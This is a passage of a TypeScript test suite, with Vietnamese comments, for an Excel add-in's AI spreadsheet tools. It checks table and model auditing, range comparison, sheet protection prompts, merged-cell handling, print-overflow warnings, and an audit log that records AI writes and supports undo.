    // Bảng sạch: STT và họ tên dòng 5–7 (không tiêu đề) không báo gì
    const clean = await run("excel_check_table", { sheet: M, address: "BE5:BF7", has_headers: false });
    expect(!(clean.findings || []).length, `Bảng sạch bị báo: ${JSON.stringify(clean.findings)}`);
    return `Bắt ${ks.length} điểm (${[...new Set(ks)].join(", ")}); sổ tính không đổi; bảng sạch không báo`;
  });

  await step("4/12/2026 · Đối chiếu hai bảng (excel_compare_ranges): mã viết khác “hd-002 ”, hợp đồng chưa thu, lần thu không có hợp đồng, một mã nhiều dòng, ô lệch — bắt đủ, không ghi gì", async () => {
    await run("excel_write_range", {
      sheet: M,
      address: "BK1",
      values: [
        ["Mã HĐ", "Bên mua", "Giá trị"],
        ["HD-001", "Minh Phát", 1200],
        ["HD-002", "Văn Tâm", 850],
        ["HD-003", "Thị Hoa", 640],
        ["HD-004", "Đất Việt", 2300],
      ],
    });
    await run("excel_write_range", {
      sheet: M,
      address: "BO1",
      values: [
        ["Mã HĐ", "Bên mua", "Đã thu"],
        ["HD-001", "Minh Phát", 400],
        ["HD-001", "Minh Phát", 300],
        ["hd-002 ", "Văn Tâm", 250],
        ["HD-003", "Thị Hoà", 640],
        ["HD-009", "Không rõ", 200],
      ],
    });
    const before = JSON.stringify(await read("BK1:BQ6", "formulas"));
    const mark = log.length;
    const r = await run("excel_compare_ranges", { address: `${M}!BK1:BM5`, address_b: `${M}!BO1:BQ6` });
    const ks = (r.findings || []).map((f: any) => f.kind);
    for (const k of ["loose_match", "only_a", "only_b", "multi", "diff"]) expect(ks.includes(k), `Đối chiếu thiếu ${k}: ${JSON.stringify(r).slice(0, 700)}`);
    const f = (k: string) => r.findings.find((x: any) => x.kind === k) || {};
    expect(/BK3$/.test(f("loose_match").cell) && /BK5$/.test(f("only_a").cell) && /BO6$/.test(f("only_b").cell) && /BL4$/.test(f("diff").cell), `Sai ô: ${JSON.stringify(r.findings.map((x: any) => [x.kind, x.cell, x.cell_b]))}`);
    // Cả cột (cắt theo vùng đã dùng), address_b không ghi sheet = sheet của bảng thứ nhất, khóa ghép "BK+BL" (phản biện #5, #15)
    const r2 = await run("excel_compare_ranges", { address: `${M}!BK:BM`, address_b: "BO1:BQ6", key_column: "BK+BL", key_column_b: "BO+BP" });
    expect(r2.ok && /BK\+BL/.test(r2.key) && r2.rows?.a === 4 && !r2.note, `Khóa ghép / cả cột / sheet mặc định sai: ${JSON.stringify(r2).slice(0, 600)}`);
    expect(log.length === mark && JSON.stringify(await read("BK1:BQ6", "formulas")) === before, "Đối chiếu không được ghi gì vào sổ tính");
    return `Bắt ${ks.length} điểm (${[...new Set(ks)].join(", ")}); khóa ghép ${r2.key}; sổ tính không đổi`;
  });

  await step("Đợt 4 · Nhóm hàng rồi bỏ nhóm", async () => {
    const g = await run("excel_insert_delete", { sheet: M, action: "group_rows", at: "2", count: 2 });
    const lvl = await Excel.run(async (ctx) => {
      const ws = ctx.workbook.worksheets.getItem(M);
      ws.getRange("2:3").hideGroupDetails("ByRows" as any);
      await ctx.sync();
      const r = ws.getRange("A2");
      r.load("rowHidden");
      await ctx.sync();
      const h = r.rowHidden;
      ws.getRange("2:3").showGroupDetails("ByRows" as any);
      await ctx.sync();
      return h;
    });
    expect(lvl === true, "Thu gọn nhóm mà hàng 2 không ẩn: nhóm chưa được tạo");
    await run("excel_insert_delete", { sheet: M, action: "ungroup_rows", at: "2", count: 2 });
    return g.message;
  });

  await step("Đợt 4 · Khóa ô công thức, chừa ô nhập (không mật khẩu), rồi bỏ bảo vệ", async () => {
    const r = await run("excel_protect", { action: "lock_formulas", sheet: M });
    let blocked = "";
    try {
      await run("excel_write_range", { sheet: M, address: "C3", values: [["1"]] });
    } catch (e: any) {
      blocked = e.message;
    }
    expect(/bảo vệ/.test(blocked), `Ghi vào ô công thức không bị chặn (hoặc câu lỗi thiếu gợi ý): ${blocked}`);
    await run("excel_write_range", { sheet: M, address: "B8", values: [["0.09"]] });
    await run("excel_write_range", { sheet: M, address: "B8", values: [["0.08"]] });
    const risk = await riskOf("excel_protect", { action: "unprotect", sheet: M });
    expect(risk, "Bỏ bảo vệ không hỏi");
    await run("excel_protect", { action: "unprotect", sheet: M });
    await run("excel_write_range", { sheet: M, address: "C3", values: [["=C2*$B$9"]] });
    return `${r.message}; ghi ô công thức bị chặn, ghi ô nhập được; đã bỏ bảo vệ`;
  });

  await step("Đợt 4 · Nhật ký AI: 5 thao tác ghi → 5 dòng; tô sáng; Hoàn tác trả màu và ghi dòng hoàn tác", async () => {
    const tlog: UndoEntry[] = [];
    const trail = withAuditTrail(base, { settings: () => ({ excelLog: true, excelHighlight: true }), describe: (c) => `Ghi ${c.args?.address || c.name}`, logSheet: NK });
    const ctx = { log: tlog, said: "Cập nhật giả định theo yêu cầu", request: "Tự kiểm tra: đổi năm giả định" };
    await Excel.run(async (c) => {
      c.workbook.worksheets.getItem(M).getRange("U3").format.fill.color = "#00B050";
      await c.sync();
    });
    for (let i = 1; i <= 5; i++) await trail.execute("excel_write_range", { sheet: M, address: `U${i}`, values: [[i === 4 ? "=1+1" : String(i * 10)]] }, ctx);
    const rows = await Excel.run(async (c) => {
      const u = c.workbook.worksheets.getItem(NK).getUsedRange(true);
      u.load("values");
      await c.sync();
      return u.values;
    });
    expect(rows.length === 6, `Sheet nhật ký có ${rows.length - 1} dòng, cần 5`);
    const r3 = rows[3];
    expect(/^\d{2}\/\d{2}\/\d{4} \d{2}:\d{2}:\d{2}$/.test(String(r3[0])) && r3[1] === M && r3[2] === "U3" && String(r3[4]) === "30", `Dòng 3 của nhật ký: ${JSON.stringify(r3)}`);
    expect(/Cập nhật giả định/.test(String(r3[5])) && /đổi năm giả định/.test(String(r3[6])), `Thiếu lý do hoặc yêu cầu: ${JSON.stringify(r3)}`);
    expect(String(rows[4][4]) === "=1+1", `Công thức trong nhật ký phải là CHỮ "=1+1", nhận ${JSON.stringify(rows[4][4])}`);
    const fill = async (a: string) =>
      Excel.run(async (c) => {
        const f = c.workbook.worksheets.getItem(M).getRange(a).format.fill;
        f.load("color");
        await c.sync();
        return String(f.color).toUpperCase();
      });
    expect((await fill("U1")) === HIGHLIGHT_COLOR && (await fill("U3")) === HIGHLIGHT_COLOR, "Ô vừa ghi chưa được tô sáng");
    // AI không được ghi vào sheet nhật ký
    let refused = "";
    try {
      await trail.execute("excel_write_range", { sheet: NK, address: "A2", values: [["x"]] }, ctx);
    } catch (e: any) {
      refused = e.message;
    }
    expect(/nhật ký/.test(refused), "Ghi vào sheet nhật ký không bị từ chối");
    for (const u of tlog.slice().reverse()) await u.undo();
    const after = await Excel.run(async (c) => {
      const u = c.workbook.worksheets.getItem(NK).getUsedRange(true);
      u.load("values");
      const v = c.workbook.worksheets.getItem(M).getRange("U1:U5");
      v.load("values");
      await c.sync();
      return { rows: u.values, cells: v.values };
    });
    expect(after.rows.length === 11 && after.rows.slice(6).every((r) => /^Hoàn tác/.test(String(r[5]))), `Sau Hoàn tác nhật ký có ${after.rows.length - 1} dòng (cần 10, 5 dòng cuối là Hoàn tác)`);
    expect(after.cells.every((r) => r[0] === ""), "Ô chưa về trống sau Hoàn tác");
    const f1 = await fill("U1");
    const f3 = await fill("U3");
    expect(f1 !== HIGHLIGHT_COLOR && f3 === "#00B050", `Sau Hoàn tác: U1 ${f1 || "không màu"}, U3 ${f3} (cần về #00B050)`);
    return "5 dòng (giờ, sheet, ô, cũ, mới, lý do, yêu cầu); công thức ghi thành chữ; AI không ghi được vào nhật ký; Hoàn tác: thêm 5 dòng, ô hết tô sáng, màu cũ trở lại";
  });

  await step("Đợt 7 · Nhật ký cho thay hàng loạt và xóa trùng: giá trị cũ / mới từng ô; khóa ô trên sheet có bố trí khóa riêng thì hỏi trước", async () => {
    const tlog: UndoEntry[] = [];
    const trail = withAuditTrail(base, { settings: () => ({ excelLog: true }), describe: (c) => `${c.name} ${c.args?.action || ""}`.trim(), logSheet: NK });
    const ctx = { log: tlog, said: "Đổi tên đơn vị", request: "Tự kiểm tra Đợt 7" };
    const logRows = () =>
      Excel.run(async (c) => {
        const u = c.workbook.worksheets.getItem(NK).getUsedRange(true);
        u.load("values");
        await c.sync();
        return u.values;
      });
    await run("excel_write_range", { sheet: M, address: "W1:W6", values: [["Đơn vị"], ["Cty A"], ["Cty B"], ["Cty A"], ["Cty C"], ["Cty A"]] });
    const n0 = (await logRows()).length;
    const rep = await trail.execute("excel_clean_data", { sheet: M, address: "W1:W6", action: "replace_all", find: "Cty A", replace: "Công ty A" }, ctx);
    expect(rep.replaced === 3 && !("__trail" in rep), `Thay hàng loạt: ${JSON.stringify(rep)}`);
    const r1 = (await logRows()).slice(n0);
    expect(r1.length === 3, `Thay 3 ô cần 3 dòng nhật ký, có ${r1.length}: ${JSON.stringify(r1)}`);
    expect(r1.map((r) => r[2]).join() === "W2,W4,W6" && r1.every((r) => r[3] === "Cty A" && r[4] === "Công ty A"), `Dòng nhật ký thiếu giá trị cũ / mới: ${JSON.stringify(r1)}`);
    const n1 = n0 + r1.length;
    const dup = await trail.execute("excel_clean_data", { sheet: M, address: "W1:W6", action: "remove_duplicates", has_headers: true }, ctx);
    expect(dup.removed === 2, `Xóa trùng: ${JSON.stringify(dup)}`);
    const r2 = (await logRows()).slice(n1);
    expect(r2.length >= 2 && r2.every((r) => /^W\d$/.test(String(r[2])) && String(r[3]) !== ""), `Xóa trùng cần các dòng nêu ô và giá trị cũ: ${JSON.stringify(r2)}`);
    for (const u of tlog.slice().reverse()) await u.undo();
    const back = await read("W1:W6");
    expect(back.map((r) => r[0]).join("|") === "Đơn vị|Cty A|Cty B|Cty A|Cty C|Cty A", `Hoàn tác chưa trả đúng dữ liệu: ${JSON.stringify(back)}`);
    await run("excel_clear_range", { sheet: M, address: "W1:W6" });

    // Khóa ô: sheet mới (mọi ô khóa theo mặc định) không hỏi; có ô mở khóa riêng thì hỏi kèm lý do
    const K = "AIDN_KT_K_" + sfx;
    await run("excel_add_sheet", { name: K });
    await run("excel_write_range", { sheet: K, address: "A1:B2", values: [["Giá", "Thuế"], ["100", "=A2*0.1"]] });
    const plainRisk = await riskOf("excel_protect", { action: "lock_formulas", sheet: K });
    await Excel.run(async (c) => {
      c.workbook.worksheets.getItem(K).getRange("A2").format.protection.locked = false;
      await c.sync();
    });
    const customRisk = await riskOf("excel_protect", { action: "lock_formulas", sheet: K });
    const locked = await Excel.run(async (c) => {
      const ws = c.workbook.worksheets.getItem(K);
      const p = ws.getRange("A2").format.protection;
      p.load("locked");
      await c.sync();
      const v = p.locked;
      ws.delete();
      await c.sync();
      return v;
    });
    expect(plainRisk === null, `Sheet mặc định mà vẫn hỏi: ${plainRisk}`);
    expect(/bố trí khóa ô riêng/.test(String(customRisk)), `Sheet có ô mở khóa riêng mà không hỏi: ${customRisk}`);
    expect(locked === false, "Chỉ hỏi thôi mà bố trí khóa đã bị đổi");
    return `Thay 3 ô → 3 dòng (W2, W4, W6: “Cty A” → “Công ty A”); xóa 2 dòng trùng → ${r2.length} dòng có giá trị cũ; Hoàn tác trả đủ; khóa ô: sheet mặc định không hỏi, sheet có ô mở khóa riêng thì hỏi, bố trí cũ còn nguyên`;
  });

  await step("5/12/2026 · Kiểm toán mô hình: NPV chiết khấu cả năm 0 (cột dọc, hàng ngang) bị bắt, công thức gợi ý tính đúng; dạng đã cộng năm 0 và *(1+r) không bị báo", async () => {
    await run("excel_write_range", {
      sheet: M,
      address: "CA1",
      values: [
        ["Năm", "Dòng tiền", "", "Lãi suất", "0.1", ""],
        ["0", "-1000", "", "=NPV(CE1,CB2:CB6)", "", ""],
        ["1", "300", "", "=CB2+NPV(CE1,CB3:CB6)", "", ""],
        ["2", "400", "", "=NPV(CE1,CB2:CB6)*(1+CE1)", "", ""],
        ["3", "500", "", "", "", ""],
        ["4", "200", "", "", "", ""],
        ["", "", "", "", "", ""],
        ["Kỳ", "0", "1", "2", "3", "4"],
        ["Dòng tiền", "-1000", "300", "400", "500", "200"],
        ["NPV", "=NPV(CE1,CB9:CF9)", "", "", "", ""],
      ],
    });
    const r = await run("excel_audit_model", { sheet: M, address: "CA1:CF10" });
    const npv = (r.findings || []).filter((f: any) => f.kind === "npv_year0");
    const at = (c: string) => npv.find((f: any) => f.cell.split("!").pop() === c);
    const cells = npv.map((f: any) => f.cell.split("!").pop()).sort();
    expect(cells.join(",") === "CB10,CD2", `NPV năm 0 tìm được: ${cells.join(",") || "không có"} (cần CB10, CD2): ${JSON.stringify(r.findings).slice(0, 600)}`);
    expect(npv.every((f: any) => f.code === "XM05"), `npv_year0 phải mang mã XM05: ${JSON.stringify(npv.map((f: any) => f.code))}`);
    const sv = at("CD2").suggestion;
    const sh = at("CB10").suggestion;
    expect(sv === "=CB2+NPV(CE1,CB3:CB6)" && sh === "=CB9+NPV(CE1,CC9:CF9)", `Gợi ý sai chiều: ${sv} | ${sh}`);
    // Công thức gợi ý tính ra đúng bằng dạng đã cộng năm 0 (CD3); dạng *(1+r) (CD4) cũng bằng — nên không báo là đúng
    await run("excel_write_range", { sheet: M, address: "CG2", values: [[sv], [sh]] });
    const v = await read("CD2:CD4");
    const g = await read("CG2:CG3");
    const same = (x: number, y: number) => Math.abs(x - y) < 1e-6;
    expect(same(g[0][0], v[1][0]) && same(g[1][0], v[1][0]), `Gợi ý tính ra ${g[0][0]} / ${g[1][0]}, dạng đúng ${v[1][0]}`);
    expect(same(v[2][0], v[1][0]) && same(v[0][0] * 1.1, v[1][0]), `NPV*(1+r) = ${v[2][0]}, dạng sai = ${v[0][0]}, dạng đúng = ${v[1][0]}`);
    return `Bắt CD2 (dọc) và CB10 (ngang); gợi ý ${sv} / ${sh} ra ${Math.round(v[1][0] * 100) / 100} (dạng sai ${Math.round(v[0][0] * 100) / 100}); CD3, CD4 không báo`;
  });

  await step("5/12/2026 · Ô trộn: soát bảng báo trộn dọc trong thân bảng (chỉ báo), trộn ngang ở tên bảng, bỏ qua dòng tổng; center_across: vùng căn giữa → căn giữa qua vùng chọn, vùng căn phải / General chỉ bỏ trộn giữ căn lề, từ chối trộn dọc; Hoàn tác trộn lại", async () => {
    await run("excel_write_range", {
      sheet: M,
      address: "CA20",
      values: [
        ["BẢNG KÊ ĐỀN BÙ", "", "", ""],
        ["STT", "Họ và tên", "Diện tích", "Số tiền"],
        ["1", "Nguyễn Văn An", "100", "1000000"],
        ["", "Nguyễn Văn An", "20", "200000"],
        ["2", "Lê Văn Bình", "80", "800000"],
        ["Tổng cộng", "", "", "=SUM(CD22:CD24)"],
      ],
    });
    await run("excel_write_range", { sheet: M, address: "CF20", values: [["Đơn vị: đồng"]] });
    await Excel.run(async (ctx) => {
      const ws = ctx.workbook.worksheets.getItem(M);
      ws.getRange("CA20:CD20").merge(false);
      ws.getRange("CA20:CD20").format.horizontalAlignment = "Center";
      ws.getRange("CA22:CA23").merge(false);
      ws.getRange("CA25:CC25").merge(false);
      ws.getRange("CF20:CH20").merge(false);
      ws.getRange("CF20:CH20").format.horizontalAlignment = "Right";
      await ctx.sync();
    });
    const state = () =>
      Excel.run(async (ctx) => {
        const ws = ctx.workbook.worksheets.getItem(M);
        const t = ws.getRange("CA20:CD20").getMergedAreasOrNullObject();
        const b = ws.getRange("CA22:CA23").getMergedAreasOrNullObject();
        const u = ws.getRange("CF20:CH20").getMergedAreasOrNullObject();
        const c = ws.getRange("CA20");
        c.load("values");
        c.format.load("horizontalAlignment");
        const n = ws.getRange("CF20");
        n.format.load("horizontalAlignment");
        await ctx.sync();
        return { title: !t.isNullObject, body: !b.isNullObject, unit: !u.isNullObject, value: c.values[0][0], align: c.format.horizontalAlignment, unitAlign: n.format.horizontalAlignment };
      });
    const before = await read("CA20:CD25", "formulas");
    const mark = log.length;
    const c = await run("excel_check_table", { sheet: M, address: "CA20:CD25" });
    const head = (c.findings || []).find((f: any) => f.kind === "merged_header");
    const body = (c.findings || []).find((f: any) => f.kind === "merged_cells");
    expect(head && /CA20:CD20/.test(head.message), `Không báo trộn ở tên bảng (độ rộng vùng trộn đọc sai?): ${JSON.stringify(c.findings).slice(0, 600)}`);
    expect(body && /CA22:CA23/.test(body.message) && /cộng trùng/.test(body.message) && !/center_across/.test(body.message), `Trộn dọc trong thân bảng báo sai: ${JSON.stringify(body)}`);
    expect(!JSON.stringify(c.findings || []).includes("CA25"), `Ô trộn ở dòng tổng bị báo: ${JSON.stringify(c.findings).slice(0, 600)}`);
    expect(log.length === mark && JSON.stringify(await read("CA20:CD25", "formulas")) === JSON.stringify(before), "Soát bảng không được ghi gì vào sổ tính");
    const ask = await riskOf("excel_format_range", { sheet: M, address: "CA20:CH25", center_across: true });
    expect(ask === null, `Vùng nhỏ có Hoàn tác mà vẫn hỏi: ${ask}`);
    const f = await run("excel_format_range", { sheet: M, address: "CA20:CH25", center_across: true });
    expect(
      /bỏ trộn 3 vùng/.test(f.message) &&
        /1 vùng căn giữa → Căn giữa qua vùng chọn \(CA20:CD20\)/.test(f.message) &&
        /1 vùng căn trái chỉ bỏ trộn/.test(f.message) &&
        /1 vùng căn phải chỉ bỏ trộn, giữ căn lề \(CF20:CH20\)/.test(f.message) &&
        /KHÔNG bỏ trộn 1 vùng trộn dọc/.test(f.message),
      `Kết quả bỏ trộn: ${f.message}`
    );
    const s1 = await state();
    expect(!s1.title && s1.body && !s1.unit && s1.value === "BẢNG KÊ ĐỀN BÙ" && s1.align === "CenterAcrossSelection" && s1.unitAlign === "Right", `Sau khi bỏ trộn: ${JSON.stringify(s1)}`);
    const only = await run("excel_format_range", { sheet: M, address: "CA22:CA23", center_across: true });
    expect(only.ok === false && /dọc/.test(only.message), `Chỉ có trộn dọc mà không từ chối: ${JSON.stringify(only)}`);
    const undo = log.pop();
    expect(undo, "Bỏ trộn không có Hoàn tác");
    await undo!.undo();
    const s2 = await state();
    expect(s2.title && s2.body && s2.unit && s2.value === "BẢNG KÊ ĐỀN BÙ" && s2.align === "Center" && s2.unitAlign === "Right", `Hoàn tác chưa trộn lại như cũ: ${JSON.stringify(s2)}`);
    // Phản biện Gemini vòng 2: center_across kèm horizontal_alignment thì cách căn người dùng chọn thắng
    const u = await run("excel_format_range", { sheet: M, address: "CA20:CD20", center_across: true, horizontal_alignment: "Left" });
    const s3 = await state();
    expect(!s3.title && s3.align === "Left" && /căn theo yêu cầu: Left/.test(u.message), `center_across kèm căn trái: ${JSON.stringify(s3)} · ${u.message}`);
    await log.pop()!.undo();
    const s4 = await state();
    expect(s4.title && s4.align === "Center", `Hoàn tác center_across kèm căn trái: ${JSON.stringify(s4)}`);
    return `Soát bảng: tên bảng ${head.cells?.[0] || head.cell} (sửa được), thân bảng CA22:CA23 (chỉ báo), dòng tổng không báo; bỏ trộn tên bảng → căn giữa qua vùng chọn, ô căn phải giữ căn phải; trộn dọc bị từ chối; Hoàn tác (một lần chạy) trộn lại cả 3 vùng; kèm căn trái thì giữ căn trái`;
  });

  await step("5/12/2026 · Nhóm 2 (chỉ báo): bảng dài chưa cố định tiêu đề, chữ bị cắt (soát bảng); cột tràn trang in thứ 2 (thiết lập in); không ghi gì khi chỉ soát", async () => {
    const N2 = "AIDN_KT_N2_" + sfx;
    const rows = 35;
    await Excel.run(async (ctx) => {
      const ws = ctx.workbook.worksheets.add(N2);
      const head = ["STT", "Họ và tên", "Ghi chú", "Năm 1", "Năm 2", "Năm 3", "Năm 4", "Năm 5", "Năm 6", "Năm 7"];
      const body = Array.from({ length: rows }, (_, i) => [i + 1, i === 0 ? "Nguyễn Thị Phương Thảo" : `Hộ ${i + 1}`, "x", 100, 200, 300, 400, 500, 600, 700]);
      ws.getRange(`A1:J${rows + 1}`).values = [head, ...body];
      ws.getRange("A:J").format.columnWidth = 78;
      ws.getRange("B:B").format.columnWidth = 30;
      await ctx.sync();
    });
    try {
      const mark = log.length;
      const c = await run("excel_check_table", { sheet: N2 });
      const kinds = (r: any) => (r.findings || []).map((f: any) => f.kind);
      const nf = (c.findings || []).find((f: any) => f.kind === "not_frozen");
      const cl = (c.findings || []).find((f: any) => f.kind === "clipped_text");
      expect(nf && /35 dòng dữ liệu nhưng chưa cố định/.test(nf.message), `Bảng ${rows} dòng chưa cố định mà không báo: ${JSON.stringify(c.findings).slice(0, 600)}`);
      expect(cl && (cl.cells || [cl.cell]).some((x: string) => /B2$/.test(x)) && !(cl.cells || [cl.cell]).some((x: string) => /B3$/.test(x)), `Chữ bị cắt ở B2 (B3 ngắn không được báo): ${JSON.stringify(cl)}`);
      expect(log.length === mark, "Soát bảng không được ghi gì");
      // Phản biện phát hành 4.23.0 (Gemini): cùng ô B2 vừa bị báo cắt chữ, xoay chữ 90° thì không báo (textOrientation đọc được, khác 0)
      const orient = (deg: number) =>
        Excel.run(async (ctx) => {
          ctx.workbook.worksheets.getItem(N2).getRange("B2").format.textOrientation = deg;
          await ctx.sync();
        });
      await orient(90);
      const cr = await run("excel_check_table", { sheet: N2 });
      await orient(0);
      const clr = (cr.findings || []).find((f: any) => f.kind === "clipped_text");
      expect(!clr || !(clr.cells || [clr.cell]).some((x: string) => /B2$/.test(x)), `Ô B2 xoay 90° mà vẫn báo chữ bị cắt: ${JSON.stringify(clr)}`);
      await run("excel_sheet", { sheet: N2, action: "freeze_rows", count: 1 });
      const c2 = await run("excel_check_table", { sheet: N2 });
      expect(!kinds(c2).includes("not_frozen"), `Đã cố định dòng tiêu đề mà vẫn báo: ${JSON.stringify(c2.findings).slice(0, 400)}`);
      await log.pop()!.undo();
      // Cố định bằng freezeAt một ô (số đo 6/12/2026: freezeAt("A1") giữ hàng 1) → hàng tiêu đề đã cố định, không báo
      await Excel.run(async (ctx) => {
        const ws = ctx.workbook.worksheets.getItem(N2);
        ws.freezePanes.freezeAt(ws.getRange("A1"));
        await ctx.sync();
      });
      const c3 = await run("excel_check_table", { sheet: N2 });
      await Excel.run(async (ctx) => {
        ctx.workbook.worksheets.getItem(N2).freezePanes.unfreeze();
        await ctx.sync();
      });
      expect(!kinds(c3).includes("not_frozen"), `freezeAt("A1") (giữ hàng 1) mà vẫn báo chưa cố định: ${JSON.stringify(c3.findings).slice(0, 400)}`);
      // In: A4 dọc, 10 cột (9 × 78pt + 30pt = 732pt) → tràn sang trang 2; co vừa 1 trang ngang thì không báo tràn
      const p1 = await run("excel_page_setup", { sheet: N2, paper: "A4", orientation: "portrait", scale: 100 });
      expect(/tràn sang trang in thứ 2/.test(p1.message) && /fit_width 1/.test(p1.message), `Cột tràn trang mà không báo: ${p1.message}`);
      await log.pop()!.undo();
      const p2 = await run("excel_page_setup", { sheet: N2, paper: "A4", orientation: "portrait", fit_width: 1 });
      expect(!/tràn sang trang/.test(p2.message), `Đã co vừa 1 trang ngang mà vẫn báo tràn: ${p2.message}`);
      await log.pop()!.undo();
      return `Soát bảng: ${nf.message.slice(0, 60)}…; chữ bị cắt ${cl.cell}, xoay 90° thì không báo; cố định 1 hàng, freezeAt A1 thì hết báo. In: ${p1.message.slice(p1.message.indexOf("cột"), p1.message.indexOf("cột") + 60)}…; co vừa trang thì không báo`;
    } finally {
      await Excel.run(async (ctx) => {
        ctx.workbook.worksheets.getItem(N2).delete();
        await ctx.sync();
      });
    }
  });

  await step("Mức 2 · Định dạng trả chữ hiển thị; cột hẹp thì báo ô ####", async () => {
    await run("excel_write_range", { sheet: M, address: "H20", values: [[1234.5, 123456789]] });
    const r1: any = await run("excel_format_range", { sheet: M, address: "H20", number_format: "#,##0.00" });
    const shown = String(r1.display_preview?.[0]?.[0] ?? "");
    expect(/^1\D?234\D50$/.test(shown), `Chữ hiển thị sau định dạng không đúng: ${JSON.stringify(r1)}`);
    expect(!/####/.test(String(r1.message)), `Cột đủ rộng mà vẫn báo ####: ${r1.message}`);
    const r2: any = await run("excel_format_range", { sheet: M, address: "I20", number_format: "#,##0", column_width: 12 });
    expect(/hiện "####"/.test(String(r2.message)) && /I20/.test(String(r2.message)), `Cột hẹp mà không báo ô I20: ${JSON.stringify(r2)}`);
    const r4: any = await run("excel_format_range", { sheet: M, address: "I20", autofit_columns: true });
    expect(!/####/.test(String(r4.message)), `Đã tự giãn cột mà vẫn báo ####: ${r4.message}`);
    const r3: any = await run("excel_format_range", { sheet: M, address: "H20", bold: true });
    expect(r3.display_preview === undefined, "Chỉ in đậm (không đổi cách hiện) mà vẫn trả xem trước");
    return `H20 hiện "${shown}"; I20 cột 12pt → báo cột hẹp; tự giãn cột → không báo; in đậm không trả xem trước`;
  });

  // Dọn: bỏ bảo vệ nếu còn, xóa sheet thử và tên vùng thử
  await Excel.run(async (ctx) => {
    const nm = ctx.workbook.names.getItemOrNullObject(NAME);
    await ctx.sync();
    if (!nm.isNullObject) nm.delete();
    for (const n of [pivotSheet, NK, M].filter(Boolean)) {
      const ws = ctx.workbook.worksheets.getItemOrNullObject(n);
      await ctx.sync();
      if (ws.isNullObject) continue;
      try {
        ws.protection.unprotect();
        await ctx.sync();
      } catch {
        /* không bảo vệ */
      }
      ws.delete();
      await ctx.sync();
    }
  }).catch(() => undefined);
}
